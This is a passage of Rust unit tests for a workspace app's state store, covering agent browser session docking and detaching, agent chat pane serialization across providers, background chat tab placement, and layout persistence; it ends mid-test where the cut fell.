        let store = AppStateStore::default();
        assert!(!store.mark_agent_browser_active("no-such-workspace"));
    }

    #[test]
    fn mark_agent_browser_inactive_clears_is_active_but_keeps_session() {
        // Backs the `close`-action wiring in control.rs: a successful
        // browser close must drop `is_active` so the GUI-mode background
        // chip/indicator/peek stop showing LIVE — while the session itself
        // (URL, cli_session_name) survives for a later reopen.
        let store = AppStateStore::default();
        let ws_id = store.snapshot().workspaces[0].workspace_id.clone();
        store.resolve_agent_browser_session(&ws_id.0, 9223);
        store.mark_agent_browser_active(&ws_id.0);
        store
            .update_agent_browser_url(&ws_id.0, "https://example.com".into())
            .unwrap();
        assert!(store.snapshot().agent_browser_sessions[0].is_active);

        let found = store.mark_agent_browser_inactive(&ws_id.0);
        assert!(found);

        let snap = store.snapshot();
        assert_eq!(snap.agent_browser_sessions.len(), 1);
        let updated = &snap.agent_browser_sessions[0];
        assert!(!updated.is_active);
        assert_eq!(updated.current_url.as_deref(), Some("https://example.com"));
    }

    #[test]
    fn mark_agent_browser_inactive_returns_false_when_no_session() {
        let store = AppStateStore::default();
        assert!(!store.mark_agent_browser_inactive("no-such-workspace"));
    }

    #[test]
    fn release_detached_agent_browser_flips_paneless_active_session() {
        // Backs the run-finished release in `agent_chat.rs`'s
        // `publish_pane_status`: a background (pane-less) session that is
        // active should flip inactive so the GUI chip stops showing LIVE.
        let store = AppStateStore::default();
        let ws_id = store.snapshot().workspaces[0].workspace_id.clone();
        store.resolve_agent_browser_session(&ws_id.0, 9223);
        store.mark_agent_browser_active(&ws_id.0);
        assert!(store.snapshot().agent_browser_sessions[0].is_active);

        let released = store.release_detached_agent_browser(&ws_id.0);
        assert!(released);

        let snap = store.snapshot();
        assert_eq!(snap.agent_browser_sessions.len(), 1);
        assert!(!snap.agent_browser_sessions[0].is_active);
    }

    #[test]
    fn release_detached_agent_browser_leaves_pane_attached_session_untouched() {
        // A pane-attached session (legacy split-pane mode) has its own
        // close lifecycle; the run-finished release must not touch it.
        let store = AppStateStore::default();
        let ws_id = store.snapshot().workspaces[0].workspace_id.clone();
        store.resolve_agent_browser_session(&ws_id.0, 9223);

        let active_pane = store.snapshot().workspaces[0].surfaces[0]
            .active_pane_id.clone();
        let (pane_id, browser_id) = store
            .create_browser_pane(&active_pane.0, None)
            .unwrap();
        store
            .attach_agent_browser_to_pane(&ws_id.0, &pane_id, &browser_id)
            .unwrap();
        assert!(store.snapshot().agent_browser_sessions[0].is_active);

        let released = store.release_detached_agent_browser(&ws_id.0);
        assert!(!released);

        let snap = store.snapshot();
        assert!(snap.agent_browser_sessions[0].is_active);
        assert!(snap.agent_browser_sessions[0].pane_id.is_some());
    }

    #[test]
    fn release_detached_agent_browser_returns_false_when_no_session_or_inactive() {
        let store = AppStateStore::default();
        assert!(!store.release_detached_agent_browser("no-such-workspace"));

        let ws_id = store.snapshot().workspaces[0].workspace_id.clone();
        store.resolve_agent_browser_session(&ws_id.0, 9223);
        // Freshly resolved session starts inactive.
        assert!(!store.release_detached_agent_browser(&ws_id.0));
    }

    // ── Right-panel deck hosting ──
    //
    // The deck's browser pane must be the *same* session as everything else,
    // just hosted somewhere the pane tree can't reach. These pin the two
    // invariants that keeps honest: one visible surface at a time, and
    // "surfaced" meaning either host.

    #[test]
    fn docking_adopts_the_session_from_its_pane_instead_of_duplicating_it() {
        let store = AppStateStore::default();
        let ws_id = store.snapshot().workspaces[0].workspace_id.clone();
        let session = store.resolve_agent_browser_session(&ws_id.0, 9223);

        let active_pane = store.snapshot().workspaces[0].surfaces[0]
            .active_pane_id.clone();
        let (pane_id, browser_id) = store
            .create_browser_pane(&active_pane.0, None)
            .unwrap();
        store
            .attach_agent_browser_to_pane(&ws_id.0, &pane_id, &browser_id)
            .unwrap();

        let (docked, adopted) = store
            .dock_agent_browser_in_right_panel(&ws_id.0)
            .unwrap();

        // The caller is handed the pane to close — the browser moved, it
        // was not cloned.
        assert_eq!(adopted, Some(pane_id));
        assert!(docked.right_panel_docked);
        assert!(docked.pane_id.is_none());
        assert!(docked.is_active);
        // Same daemon: the session name (and therefore the port, the
        // cookies and the page) is untouched by the move.
        assert_eq!(docked.cli_session_name, session.cli_session_name);
        assert_eq!(docked.session_id, session.session_id);
    }

    #[test]
    fn a_docked_session_counts_as_surfaced_so_no_second_pane_is_spawned() {
        let store = AppStateStore::default();
        let ws_id = store.snapshot().workspaces[0].workspace_id.clone();
        store.resolve_agent_browser_session(&ws_id.0, 9223);
        let (docked, adopted) = store
            .dock_agent_browser_in_right_panel(&ws_id.0)
            .unwrap();

        assert_eq!(adopted, None);
        // This is what `control.rs`'s auto-create gate reads.
        assert!(docked.is_surfaced());
    }

    #[test]
    fn attaching_to_a_pane_undocks_the_panel_so_only_one_surface_holds_it() {
        let store = AppStateStore::default();
        let ws_id = store.snapshot().workspaces[0].workspace_id.clone();
        store.resolve_agent_browser_session(&ws_id.0, 9223);
        store.dock_agent_browser_in_right_panel(&ws_id.0).unwrap();

        let active_pane = store.snapshot().workspaces[0].surfaces[0]
            .active_pane_id.clone();
        let (pane_id, browser_id) = store
            .create_browser_pane(&active_pane.0, None)
            .unwrap();
        store
            .attach_agent_browser_to_pane(&ws_id.0, &pane_id, &browser_id)
            .unwrap();

        let snap = store.snapshot();
        assert!(!snap.agent_browser_sessions[0].right_panel_docked);
        assert!(snap.agent_browser_sessions[0].pane_id.is_some());
    }

    #[test]
    fn undocking_records_an_explicit_close_but_keeps_the_session() {
        let store = AppStateStore::default();
        let ws_id = store.snapshot().workspaces[0].workspace_id.clone();
        store.resolve_agent_browser_session(&ws_id.0, 9223);
        store.dock_agent_browser_in_right_panel(&ws_id.0).unwrap();

        assert!(store.undock_agent_browser_from_right_panel(&ws_id.0, true));
        let snap = store.snapshot();
        assert!(!snap.agent_browser_sessions[0].right_panel_docked);
        assert!(snap.agent_browser_sessions[0].user_dismissed);
        // The session (and its Chromium) survives the tab closing.
        assert_eq!(snap.agent_browser_sessions.len(), 1);

        // Not docked any more, so a second undock is a no-op.
        assert!(!store.undock_agent_browser_from_right_panel(&ws_id.0, true));
    }

    #[test]
    fn a_run_ending_does_not_kill_a_browser_the_user_is_looking_at() {
        let store = AppStateStore::default();
        let ws_id = store.snapshot().workspaces[0].workspace_id.clone();
        store.resolve_agent_browser_session(&ws_id.0, 9223);
        store.dock_agent_browser_in_right_panel(&ws_id.0).unwrap();

        // `release_detached_agent_browser` reaps *background* sessions when
        // the run that opened them settles. A docked one has a surface and
        // its own lifecycle, exactly like a pane-attached one.
        assert!(!store.release_detached_agent_browser(&ws_id.0));
        assert!(store.snapshot().agent_browser_sessions[0].is_active);
    }

    #[test]
    fn user_browser_close_destroys_session() {
        let store = AppStateStore::default();
        let active_pane = store.snapshot().workspaces[0].surfaces[0]
            .active_pane_id.clone();
        let (pane_id, _browser_id) = store
            .create_browser_pane(&active_pane.0, None)
            .unwrap();

        assert_eq!(store.snapshot().browser_sessions.len(), 1);

        // close_pane removes BrowserSessionSnapshot
        store.close_pane(&pane_id.0).unwrap();
        assert_eq!(store.snapshot().browser_sessions.len(), 0);
    }

    #[test]
    fn agent_browser_pane_close_preserves_session() {
        let store = AppStateStore::default();
        let ws_id = store.snapshot().workspaces[0].workspace_id.clone();
        let _session = store.resolve_agent_browser_session(&ws_id.0, 9223);

        let active_pane = store.snapshot().workspaces[0].surfaces[0]
            .active_pane_id.clone();
        let (pane_id, browser_id) = store
            .create_browser_pane(&active_pane.0, None)
            .unwrap();

        store
            .attach_agent_browser_to_pane(&ws_id.0, &pane_id, &browser_id)
            .unwrap();

        // Detach before close (simulates what close_pane command does)
        store.detach_agent_browser_from_pane(&browser_id.0, true);

        // close_pane removes BrowserSessionSnapshot but agent session survives
        store.close_pane(&pane_id.0).unwrap();

        let snap = store.snapshot();
        assert_eq!(snap.browser_sessions.len(), 0);
        assert_eq!(snap.agent_browser_sessions.len(), 1);
        assert!(snap.agent_browser_sessions[0].pane_id.is_none());
    }

    #[test]
    fn workspace_close_removes_agent_session() {
        let store = AppStateStore::default();
        let ws1_id = store.snapshot().workspaces[0].workspace_id.clone();
        let ws2_id = store.create_workspace_at_path(std::path::PathBuf::from("/tmp"));

        store.resolve_agent_browser_session(&ws1_id.0, 9223);
        store.resolve_agent_browser_session(&ws2_id.0, 9223);
        assert_eq!(store.snapshot().agent_browser_sessions.len(), 2);

        store.close_workspace(&ws2_id.0).unwrap();

        let snap = store.snapshot();
        assert_eq!(snap.agent_browser_sessions.len(), 1);
        assert_eq!(snap.agent_browser_sessions[0].workspace_id, ws1_id);
    }

    #[test]
    fn find_detached_finds_correct_workspace() {
        let store = AppStateStore::default();
        let ws1_id = store.snapshot().workspaces[0].workspace_id.clone();
        let ws2_id = store.create_workspace_at_path(std::path::PathBuf::from("/tmp"));

        let _s1 = store.resolve_agent_browser_session(&ws1_id.0, 9223);
        let _s2 = store.resolve_agent_browser_session(&ws2_id.0, 9223);

        // Create and attach browser panes in both workspaces
        let pane1 = store.snapshot().workspaces[0].surfaces[0]
            .active_pane_id.clone();
        let (pane_id1, browser_id1) = store
            .create_browser_pane(&pane1.0, None)
            .unwrap();
        store
            .attach_agent_browser_to_pane(&ws1_id.0, &pane_id1, &browser_id1)
            .unwrap();

        let pane2 = store.snapshot().workspaces[1].surfaces[0]
            .active_pane_id.clone();
        let (pane_id2, browser_id2) = store
            .create_browser_pane(&pane2.0, None)
            .unwrap();
        store
            .attach_agent_browser_to_pane(&ws2_id.0, &pane_id2, &browser_id2)
            .unwrap();

        // Detach ws1 only
        store.detach_agent_browser_from_pane(&browser_id1.0, true);

        assert!(store.find_detached_agent_browser(&ws1_id.0).is_some());
        assert!(store.find_detached_agent_browser(&ws2_id.0).is_none());
    }

    // ── Dismissed vs non-dismissed detach tests ──

    #[test]
    fn detach_dismissed_true_sets_user_dismissed() {
        let store = AppStateStore::default();
        let ws_id = store.snapshot().workspaces[0].workspace_id.clone();
        store.resolve_agent_browser_session(&ws_id.0, 9223);

        let active_pane = store.snapshot().workspaces[0].surfaces[0]
            .active_pane_id.clone();
        let (pane_id, browser_id) = store
            .create_browser_pane(&active_pane.0, None)
            .unwrap();
        store
            .attach_agent_browser_to_pane(&ws_id.0, &pane_id, &browser_id)
            .unwrap();

        store.detach_agent_browser_from_pane(&browser_id.0, true);

        let snap = store.snapshot();
        assert!(snap.agent_browser_sessions[0].user_dismissed);
        assert!(snap.agent_browser_sessions[0].pane_id.is_none());
    }

    #[test]
    fn detach_dismissed_false_does_not_set_user_dismissed() {
        let store = AppStateStore::default();
        let ws_id = store.snapshot().workspaces[0].workspace_id.clone();
        store.resolve_agent_browser_session(&ws_id.0, 9223);

        let active_pane = store.snapshot().workspaces[0].surfaces[0]
            .active_pane_id.clone();
        let (pane_id, browser_id) = store
            .create_browser_pane(&active_pane.0, None)
            .unwrap();
        store
            .attach_agent_browser_to_pane(&ws_id.0, &pane_id, &browser_id)
            .unwrap();

        store.detach_agent_browser_from_pane(&browser_id.0, false);

        let snap = store.snapshot();
        assert!(!snap.agent_browser_sessions[0].user_dismissed);
        assert!(snap.agent_browser_sessions[0].pane_id.is_none());
    }

    #[test]
    fn after_non_dismissed_detach_pane_can_be_auto_created() {
        let store = AppStateStore::default();
        let ws_id = store.snapshot().workspaces[0].workspace_id.clone();
        store.resolve_agent_browser_session(&ws_id.0, 9223);

        let active_pane = store.snapshot().workspaces[0].surfaces[0]
            .active_pane_id.clone();
        let (pane_id, browser_id) = store
            .create_browser_pane(&active_pane.0, None)
            .unwrap();
        store
            .attach_agent_browser_to_pane(&ws_id.0, &pane_id, &browser_id)
            .unwrap();

        // Tab close: dismissed=false
        store.detach_agent_browser_from_pane(&browser_id.0, false);

        let session = store.resolve_agent_browser_session(&ws_id.0, 9223);
        let should_create = session.pane_id.is_none() && !session.user_dismissed;
        assert!(should_create, "Pane should be auto-creatable after non-dismissed detach");
    }

    #[test]
    fn after_dismissed_detach_pane_cannot_be_auto_created() {
        let store = AppStateStore::default();
        let ws_id = store.snapshot().workspaces[0].workspace_id.clone();
        store.resolve_agent_browser_session(&ws_id.0, 9223);

        let active_pane = store.snapshot().workspaces[0].surfaces[0]
            .active_pane_id.clone();
        let (pane_id, browser_id) = store
            .create_browser_pane(&active_pane.0, None)
            .unwrap();
        store
            .attach_agent_browser_to_pane(&ws_id.0, &pane_id, &browser_id)
            .unwrap();

        // User close: dismissed=true
        store.detach_agent_browser_from_pane(&browser_id.0, true);

        let session = store.resolve_agent_browser_session(&ws_id.0, 9223);
        let should_create = session.pane_id.is_none() && !session.user_dismissed;
        assert!(!should_create, "Pane should NOT be auto-creatable after dismissed detach");
    }

    #[test]
    fn preset_workspace_reuses_default_tab() {
        let store = AppStateStore::default();
        let ws_id = store.create_workspace_with_layout(
            PathBuf::from("/tmp/codemux"),
            WorkspacePresetLayout::Single,
        );

        // Workspace starts with exactly 1 default "Terminal" tab.
        let snap = store.snapshot();
        let ws = workspace_by_id(&snap, &ws_id);
        assert_eq!(ws.tabs.len(), 1);
        assert_eq!(ws.tabs[0].title, "Terminal");
        assert!(ws.tabs[0].icon.is_none());

        // --- Single-command preset: reuse the default tab ---
        let default_tab_id = ws.tabs[0].tab_id.clone();
        let default_session = collect_terminal_sessions(&ws.surfaces)
            .into_iter()
            .next()
            .expect("default tab should have a terminal session");
        drop(snap);

        // Rename + set icon on the existing tab (mirrors workspace.rs reuse path).
        store
            .rename_tab(&ws_id.0, &default_tab_id, "Claude Code".into())
            .unwrap();
        store
            .set_tab_icon(&ws_id.0, &default_tab_id, Some("claude".into()))
            .unwrap();

        let snap = store.snapshot();
        let ws = workspace_by_id(&snap, &ws_id);
        assert_eq!(ws.tabs.len(), 1, "single-command preset should reuse the default tab");
        assert_eq!(ws.tabs[0].title, "Claude Code");
        assert_eq!(ws.tabs[0].icon.as_deref(), Some("claude"));

        // Session ID should be unchanged.
        let session_after = collect_terminal_sessions(&ws.surfaces)
            .into_iter()
            .next()
            .unwrap();
        assert_eq!(default_session, session_after, "session ID must be stable after rename");
        drop(snap);

        // --- Multi-command preset: second command creates a new tab ---
        let (new_tab_id, new_session) = store
            .create_tab(&ws_id.0, TabKind::Terminal)
            .expect("create_tab for second command should succeed");
        store
            .rename_tab(&ws_id.0, &new_tab_id, "Claude Code".into())
            .unwrap();
        store
            .set_tab_icon(&ws_id.0, &new_tab_id, Some("claude".into()))
            .unwrap();

        let snap = store.snapshot();
        let ws = workspace_by_id(&snap, &ws_id);
        assert_eq!(ws.tabs.len(), 2, "two-command preset should produce exactly 2 tabs");
        assert_ne!(
            ws.tabs[0].tab_id, ws.tabs[1].tab_id,
            "tabs should have distinct IDs"
        );
        assert!(new_session.is_some(), "new tab should have its own session");
        assert_ne!(
            default_session,
            new_session.unwrap().0,
            "new tab session must differ from the reused default"
        );
    }

    /// `PaneNodeSnapshot::AgentChat` must round-trip through serde
    /// cleanly so persisted layouts restore chat panes after a
    /// restart.
    #[test]
    fn agent_chat_pane_serde_round_trips() {
        use crate::agent_provider::ProviderKind;

        let node = PaneNodeSnapshot::AgentChat {
            pane_id: PaneId("pane-42".into()),
            title: "Agent Chat".into(),
            thread_id: Some("thread-abc".into()),
            provider: Some(ProviderKind::Claude),
            cwd: Some("/tmp/project".into()),
        };
        let json = serde_json::to_string(&node).expect("serialize agent_chat pane");
        let round: PaneNodeSnapshot =
            serde_json::from_str(&json).expect("deserialize agent_chat pane");
        match round {
            PaneNodeSnapshot::AgentChat {
                pane_id,
                title,
                thread_id,
                provider,
                cwd,
            } => {
                assert_eq!(pane_id.0, "pane-42");
                assert_eq!(title, "Agent Chat");
                assert_eq!(thread_id, Some("thread-abc".to_string()));
                assert_eq!(provider, Some(ProviderKind::Claude));
                assert_eq!(cwd, Some("/tmp/project".to_string()));
            }
            other => panic!("expected AgentChat variant, got {other:?}"),
        }
    }

    /// Step 12 Stage 4 — chat panes must round-trip through serde for
    /// all three provider variants, not just Claude. The picker UI now
    /// emits `Some(Codex)` and `Some(OpenCode)` from the rail click
    /// handler, so persisting and rehydrating those values must keep
    /// the variant intact.
    #[test]
    fn agent_chat_pane_serde_round_trips_for_every_provider_variant() {
        use crate::agent_provider::ProviderKind;
        for kind in [
            ProviderKind::Claude,
            ProviderKind::Codex,
            ProviderKind::OpenCode,
        ] {
            let node = PaneNodeSnapshot::AgentChat {
                pane_id: PaneId("pane-1".into()),
                title: "Agent Chat".into(),
                thread_id: None,
                provider: Some(kind),
                cwd: None,
            };
            let json = serde_json::to_string(&node).expect("serialize");
            let round: PaneNodeSnapshot =
                serde_json::from_str(&json).expect("deserialize");
            match round {
                PaneNodeSnapshot::AgentChat { provider, .. } => {
                    assert_eq!(
                        provider,
                        Some(kind),
                        "provider variant {kind:?} must survive serde round-trip"
                    );
                }
                other => panic!("expected AgentChat variant, got {other:?}"),
            }
        }
    }

    /// Unset optional fields must survive the round-trip without being
    /// re-populated. `thread_id`, `provider`, and `cwd` are all
    /// `#[serde(default)]` so `None` serializes to `null`.
    #[test]
    fn agent_chat_pane_defaults_round_trip() {
        let node = PaneNodeSnapshot::AgentChat {
            pane_id: PaneId("pane-99".into()),
            title: "Agent Chat".into(),
            thread_id: None,
            provider: None,
            cwd: None,
        };
        let json = serde_json::to_string(&node).unwrap();
        let round: PaneNodeSnapshot = serde_json::from_str(&json).unwrap();
        match round {
            PaneNodeSnapshot::AgentChat {
                thread_id,
                provider,
                cwd,
                ..
            } => {
                assert!(thread_id.is_none());
                assert!(provider.is_none());
                assert!(cwd.is_none());
            }
            _ => panic!("wrong variant after round-trip"),
        }
    }

    /// Legacy `AgentChat` payloads without the optional fields (e.g.
    /// produced by an older binary) should deserialize, with the
    /// missing fields defaulting to `None`.
    #[test]
    fn agent_chat_pane_deserializes_without_optional_fields() {
        let json = r#"{"kind":"agent_chat","pane_id":"pane-7","title":"Agent Chat"}"#;
        let round: PaneNodeSnapshot = serde_json::from_str(json).unwrap();
        match round {
            PaneNodeSnapshot::AgentChat {
                pane_id,
                title,
                thread_id,
                provider,
                cwd,
            } => {
                assert_eq!(pane_id.0, "pane-7");
                assert_eq!(title, "Agent Chat");
                assert!(thread_id.is_none());
                assert!(provider.is_none());
                assert!(cwd.is_none());
            }
            _ => panic!("wrong variant"),
        }
    }

    #[test]
    fn create_agent_chat_pane_inserts_into_active_surface() {
        let store = AppStateStore::default();
        let snapshot = store.snapshot();
        let workspace_id = snapshot.active_workspace_id.clone();

        let pane_id = store
            .create_agent_chat_pane(&workspace_id.0, None, None, None, None)
            .expect("create_agent_chat_pane should succeed");

        let after = store.snapshot();
        let workspace = workspace_by_id(&after, &workspace_id);
        let surface = &workspace.surfaces[0];
        assert_eq!(surface.active_pane_id, pane_id);
        assert!(pane_tree_contains_pane(&surface.root, &pane_id.0));
    }

    #[test]
    fn create_agent_chat_pane_on_missing_workspace_errors() {
        let store = AppStateStore::default();
        let err = store
            .create_agent_chat_pane("does-not-exist", None, None, None, None)
            .unwrap_err();
        assert!(err.contains("does-not-exist"));
    }

    #[test]
    fn set_agent_chat_thread_id_binds_chat_pane() {
        let store = AppStateStore::default();
        let snapshot = store.snapshot();
        let workspace_id = snapshot.active_workspace_id.clone();
        let pane_id = store
            .create_agent_chat_pane(&workspace_id.0, None, None, None, None)
            .unwrap();

        assert!(store.agent_chat_thread_id(&pane_id.0).is_none());
        let ok = store.set_agent_chat_thread_id(&pane_id.0, Some("thread-xyz".into()));
        assert!(ok);
        assert_eq!(
            store.agent_chat_thread_id(&pane_id.0),
            Some("thread-xyz".into())
        );
    }

    /// A pane created with a thread id is never observable unbound, which is
    /// what stops a second client from auto-starting its own session on it.
    #[test]
    fn create_agent_chat_pane_with_thread_publishes_it_bound() {
        use crate::agent_provider::ProviderKind;

        let store = AppStateStore::default();
        let workspace_id = store.snapshot().active_workspace_id.clone();
        let pane_id = store
            .create_agent_chat_pane(
                &workspace_id.0,
                Some(ProviderKind::Claude),
                None,
                None,
                Some("thread-bound-at-create".into()),
            )
            .expect("create_agent_chat_pane should succeed");

        assert_eq!(
            store.agent_chat_pane_thread(&pane_id.0),
            Some((
                ProviderKind::Claude,
                "thread-bound-at-create".to_string()
            ))
        );
    }

    /// Two clients promoting the same draft must land on ONE pane — and on
    /// screen, not in whatever hidden tab the pane happens to live in.
    #[test]
    fn create_agent_chat_pane_with_existing_thread_reuses_pane() {
        use crate::agent_provider::ProviderKind;

        let store = AppStateStore::default();
        let workspace_id = store.snapshot().active_workspace_id.clone();
        let (first, created) = store
            .create_or_reuse_agent_chat_pane(
                &workspace_id.0,
                Some(ProviderKind::Claude),
                None,
                None,
                Some("thread-shared".into()),
            )
            .unwrap();
        assert!(created);
        let nodes_after_first = count_agent_chat_panes(&store);

        let (second, created_again) = store
            .create_or_reuse_agent_chat_pane(
                &workspace_id.0,
                Some(ProviderKind::Codex),
                None,
                None,
                Some("thread-shared".into()),
            )
            .unwrap();

        assert_eq!(second, first);
        assert!(!created_again);
        assert_eq!(count_agent_chat_panes(&store), nodes_after_first);
    }

    /// Reuse must activate the pane it returns. A `NewTab` launch whose
    /// thread already has a pane in another tab would otherwise resolve to a
    /// pane the user cannot see.
    #[test]
    fn create_agent_chat_pane_reuse_activates_the_existing_pane() {
        use crate::agent_provider::ProviderKind;
        use crate::presets::LaunchMode;

        let store = AppStateStore::default();
        let workspace_id = store.snapshot().active_workspace_id.clone();
        let bound = store
            .create_agent_chat_pane(
                &workspace_id.0,
                Some(ProviderKind::Claude),
                None,
                Some(LaunchMode::NewTab),
                Some("thread-hidden".into()),
            )
            .unwrap();
        let bound_surface = active_surface_id(&store, &workspace_id.0);

        // A second tab takes focus away from the bound pane's tab.
        store
            .create_agent_chat_pane(
                &workspace_id.0,
                Some(ProviderKind::Claude),
                None,
                Some(LaunchMode::NewTab),
                None,
            )
            .unwrap();
        assert_ne!(active_surface_id(&store, &workspace_id.0), bound_surface);

        let (reused, created) = store
            .create_or_reuse_agent_chat_pane(
                &workspace_id.0,
                Some(ProviderKind::Claude),
                None,
                Some(LaunchMode::NewTab),
                Some("thread-hidden".into()),
            )
            .unwrap();
        assert_eq!(reused, bound);
        assert!(!created);

        let snapshot = store.snapshot();
        let workspace = snapshot
            .workspaces
            .iter()
            .find(|w| w.workspace_id.0 == workspace_id.0)
            .unwrap();
        assert_eq!(workspace.active_surface_id, bound_surface);
        let surface = workspace
            .surfaces
            .iter()
            .find(|s| s.surface_id == bound_surface)
            .unwrap();
        assert_eq!(surface.active_pane_id, bound);
        let active_tab = workspace
            .tabs
            .iter()
            .find(|tab| tab.tab_id == workspace.active_tab_id)
            .unwrap();
        assert_eq!(active_tab.surface_id.as_ref(), Some(&bound_surface));
        assert_eq!(snapshot.active_workspace_id.0, workspace_id.0);
    }

    #[test]
    fn create_background_chat_tab_selects_the_first_chat_of_an_empty_workspace() {
        use crate::agent_provider::ProviderKind;

        let store = AppStateStore::default();
        let desktop = store.snapshot().active_workspace_id.clone();
        let child = AppStateStore::reserve_workspace_id();
        store
            .create_chat_child_workspace(&child, &desktop.0, "/repo", "Add slugify helper")
            .unwrap();
        let pane = store
            .create_background_chat_tab(&child.0, ProviderKind::Codex, Some("/repo".into()), "child-thread", "parent-thread", &[], "Codex · Add slugify helper")
            .unwrap();

        assert_eq!(store.snapshot().active_workspace_id, desktop, "the desktop stays where it was");
        let ws = store.find_workspace(&child.0).unwrap();
        let surface = ws.surfaces.iter().find(|s| s.active_pane_id == pane).unwrap();
        assert_eq!(ws.active_surface_id, surface.surface_id);
        let tab = ws.tabs.iter().find(|t| t.tab_id == ws.active_tab_id).unwrap();
        assert_eq!(tab.surface_id.as_ref(), Some(&surface.surface_id));
    }

    /// A delegated chat opens as its own tab right after the chat that
    /// started it, bound and titled, while the user's focus stays put.
    #[test]
    fn create_background_chat_tab_keeps_focus_and_sits_beside_its_parent() {
        use crate::agent_provider::ProviderKind;
        use crate::presets::LaunchMode;

        let store = AppStateStore::default();
        let workspace_id = store.snapshot().active_workspace_id.clone();
        store
            .create_agent_chat_pane(
                &workspace_id.0,
                Some(ProviderKind::Claude),
                None,
                Some(LaunchMode::NewTab),
                Some("parent-thread".into()),
            )
            .unwrap();
        // A later tab holds focus, so "beside the parent" is not "at the end".
        store
            .create_agent_chat_pane(
                &workspace_id.0,
                Some(ProviderKind::Claude),
                None,
                Some(LaunchMode::NewTab),
                None,
            )
            .unwrap();
        let workspace_of = |store: &AppStateStore| {
            store
                .snapshot()
                .workspaces
                .into_iter()
                .find(|w| w.workspace_id == workspace_id)
                .expect("workspace should exist")
        };
        let before = workspace_of(&store);
        let tab_count = before.tabs.len();

        let pane = store
            .create_background_chat_tab(
                &workspace_id.0,
                ProviderKind::Codex,
                Some("/repo".into()),
                "child-thread",
                "parent-thread",
                &[],
                "Codex · Add slugify helper",
            )
            .unwrap();

        let after = workspace_of(&store);
        assert_eq!(store.snapshot().active_workspace_id, workspace_id);
        assert_eq!(after.active_tab_id, before.active_tab_id);
        assert_eq!(after.active_surface_id, before.active_surface_id);
        assert_eq!(after.tabs.len(), tab_count + 1);
        assert_eq!(
            store.agent_chat_pane_thread(&pane.0),
            Some((ProviderKind::Codex, "child-thread".to_string()))
        );
        let surface_of = |thread: &str| {
            after
                .surfaces
                .iter()
                .find(|s| find_agent_chat_pane_id(&s.root, thread).is_some())
                .map(|s| s.surface_id.clone())
                .expect("thread should have a surface")
        };
        let tab_index = |surface: SurfaceId| {
            after
                .tabs
                .iter()
                .position(|t| t.surface_id.as_ref() == Some(&surface))
                .expect("surface should have a tab")
        };
        let parent_index = tab_index(surface_of("parent-thread"));
        let child_index = tab_index(surface_of("child-thread"));
        assert_eq!(child_index, parent_index + 1);
        assert_eq!(after.tabs[child_index].title, "Codex · Add slugify helper");
        let child_surface = after
            .surfaces
            .iter()
            .find(|s| s.surface_id == surface_of("child-thread"))
            .unwrap();
        assert_eq!(child_surface.title, "Codex · Add slugify helper");

        // Idempotent on the thread: no second tab, focus still untouched.
        let again = store
            .create_background_chat_tab(
                &workspace_id.0,
                ProviderKind::Codex,
                None,
                "child-thread",
                "parent-thread",
                &[],
                "ignored",
            )
            .unwrap();
        assert_eq!(again, pane);
        let last = workspace_of(&store);
        assert_eq!(last.tabs.len(), tab_count + 1);
        assert_eq!(last.active_tab_id, before.active_tab_id);
        assert_eq!(last.active_surface_id, before.active_surface_id);

        // A later sibling goes after the earlier one, not between it and the
        // parent, so the tabs read in the order they were started.
        store
            .create_background_chat_tab(
                &workspace_id.0,
                ProviderKind::Claude,
                None,
                "second-child",
                "parent-thread",
                &["child-thread".to_string()],
                "Claude · Review the parser",
            )
            .unwrap();
        let ordered = workspace_of(&store);
        let titles: Vec<&str> = ordered
            .tabs
            .iter()
            .skip(parent_index + 1)
            .take(2)
            .map(|tab| tab.title.as_str())
            .collect();
        assert_eq!(
            titles,
            vec!["Codex · Add slugify helper", "Claude · Review the parser"]
        );
        assert_eq!(ordered.active_tab_id, before.active_tab_id);
    }

    fn active_surface_id(store: &AppStateStore, workspace_id: &str) -> SurfaceId {
        store
            .snapshot()
            .workspaces
            .iter()
            .find(|w| w.workspace_id.0 == workspace_id)
            .expect("workspace should exist")
            .active_surface_id
            .clone()
    }

    fn count_agent_chat_panes(store: &AppStateStore) -> usize {
        fn walk(node: &PaneNodeSnapshot) -> usize {
            match node {
                PaneNodeSnapshot::AgentChat { .. } => 1,
                PaneNodeSnapshot::Split { children, .. } => children.iter().map(walk).sum(),
                _ => 0,
            }
        }
        store
            .snapshot()
            .workspaces
            .iter()
            .flat_map(|workspace| workspace.surfaces.iter())
            .map(|surface| walk(&surface.root))
            .sum()
    }

    /// The compare-and-set that keeps a second client from stealing a pane
    /// whose session is still spawning, plus the rollback path.
    #[test]
    fn local_import_workspace_classification_survives_host_metadata_changes() {
        let store = AppStateStore::default();
        store.clear_workspaces();
        let db = crate::database::DatabaseStore::new_in_memory();
        let session = crate::local_session_import::ParsedSession {
            native_id: uuid::Uuid::from_u128(42),
            source_id: "11111111-1111-4111-8111-111111111111".into(),
            provider: "claude".into(),
            cwd: "/synthetic/project".into(),
            last_active_at: "2026-09-29T10:00:00Z".into(),
            messages: vec![("user".into(), "Synthetic".into())],
        };
        store.import_local_sessions(&db, &[session]).unwrap();
        let id = store.snapshot().workspaces[0].workspace_id.clone();
        assert!(store.snapshot().workspaces[0].is_local_import_snapshot_only());
        store.set_workspace_host_id(&id.0, Some(17)).unwrap();
        let saved: AppStateSnapshot =
            serde_json::from_slice(&serde_json::to_vec(&store.snapshot()).unwrap()).unwrap();
        assert!(
            saved.workspaces[0].is_local_import_snapshot_only(),
            "host metadata is not live-workspace intent"
        );
        let mut legacy = store.snapshot();
        legacy.workspaces[0].host_id = None;
        legacy.workspaces[0].imported_snapshot_only = None;
        assert!(legacy.workspaces[0].is_local_import_snapshot_only());
        let mut remote = legacy.workspaces[0].clone();
        remote.remote_cwd = Some("/remote/project".into());
        assert!(
            !remote.is_local_import_snapshot_only(),
            "legacy remote attachment is not imported history"
        );
        store.replace_snapshot(legacy);
        store.set_workspace_host_id(&id.0, Some(17)).unwrap();
        assert!(
            store.snapshot().workspaces[0].is_local_import_snapshot_only(),
            "restoring a legacy import must seal its classification"
        );
    }

    #[test]
    fn layout_handoff_drains_an_in_flight_write_and_rejects_late_writes() {
        if crate::test_isolation::isolated(
            "state::state_impl::tests::layout_handoff_drains_an_in_flight_write_and_rejects_late_writes",
        ) {
            return;
        }

        let path = persisted_layout_path().unwrap();
        let root = path.parent().unwrap();
        let owner = acquire_layout_lock().unwrap();
        let store = AppStateStore::default();
        store.clear_workspaces();
        store.create_empty_workspace_at_path(root.join("earlier"));
        let earlier_snapshot = store.snapshot();
        let final_workspace = store.create_empty_workspace_at_path(root.join("final"));

